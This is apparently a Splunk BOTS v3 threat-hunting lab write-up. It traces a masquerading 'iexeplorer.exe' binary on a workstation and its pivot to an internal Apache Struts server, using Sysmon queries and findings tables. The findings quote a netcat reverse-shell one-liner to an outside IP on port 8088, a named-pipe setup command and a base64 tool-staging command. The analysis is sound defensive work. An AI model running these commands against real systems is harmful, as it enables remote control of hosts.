# Scenario 03 — Masquerading binary: `iexeplorer.exe` and the pivot to the internal web server

**Storyline:** Frothly (FYODOR-L → internal server 192.168.9.30) · **Data:** Sysmon Event IDs 1 & 3 · **ATT&CK:** T1036 (Masquerading), T1190 (Exploit Public-Facing Application — Apache Struts), T1105 (Ingress Tool Transfer), T1071.001 (C2)

## Question

A binary named `iexeplorer.exe` (note the spelling) is running from an unusual path on FYODOR-L. Establish its process lineage and determine what it was used for.

## SPL

```spl
index=botsv3 earliest=0 sourcetype="xmlwineventlog:microsoft-windows-sysmon/operational" iexeplorer.exe
| rex field=_raw "Name='Image'>(?<image>[^<]+)<"
| rex field=_raw "Name='User'>(?<user>[^<]+)<"
| rex field=_raw "Name='ParentImage'>(?<parent_image>[^<]+)<"
| stats count BY host, user, image, parent_image
| sort - count
```

```spl
index=botsv3 earliest=0 sourcetype="xmlwineventlog:microsoft-windows-sysmon/operational" "<EventID>1</EventID>" iexeplorer.exe
| rex field=_raw "Name='CommandLine'>(?<command_line>[^<]+)<"
| stats count BY command_line
| sort - count
```

## Findings

**Lineage** — every occurrence is on one host, under one user:

| host | user | image | parent | events |
|---|---|---|---|---|
| FYODOR-L | AzureAD\FyodorMalteskesko | `C:\Windows\Temp\unziped\lsof-master\iexeplorer.exe` | `powershell.exe` | 17 |
| FYODOR-L | AzureAD\FyodorMalteskesko | `C:\Windows\Temp\unziped\lsof-master\iexeplorer.exe` | `iexeplorer.exe` (self) | 17 |

**What it ran.** The binary is a repurposed tool pointed at Frothly's internal inventory web app, `http://192.168.9.30:8080/frothlyinventory/showcase.action` — an Apache Struts endpoint — passing it shell commands to execute server-side, including:

- A **reverse-shell attempt** to the Scenario 01 C2 address: `"/bin/sh 0</tmp/backpipe | nc 45.77.53.176 8088 1>/tmp/backpipe"` (with a companion `mknod /tmp/backpipe p` command to create the named pipe) — 2 executions each.
- **Tool staging on the server:** `base64 --decode /tmp/colonel > /tmp/colonel.c` — decoding a transferred file (`colonel`) into a `.c` source/binary on the target.

## Analyst note

Three independent masquerade signals stack up: the name is a one-letter corruption of `iexplore.exe`, it lives under `C:\Windows\Temp\unziped\lsof-master\` instead of any Internet Explorer path, and its parent is PowerShell — the implant from Scenarios 01–02. Operationally this is the pivot point of the intrusion: the operator used the compromised workstation as a launchpad to exploit an internal Struts application (the `showcase.action` endpoint is the classic Struts2 showcase app) and tried to open a second, interactive channel (port 8088) distinct from the HTTPS beacon on 443.

## Evidence

- `evidence/s3q1_iexeplorer_lineage.csv` — host/user/image/parent breakdown
- `evidence/s3q2_iexeplorer_commands.csv` — distinct command lines executed (15 rows)
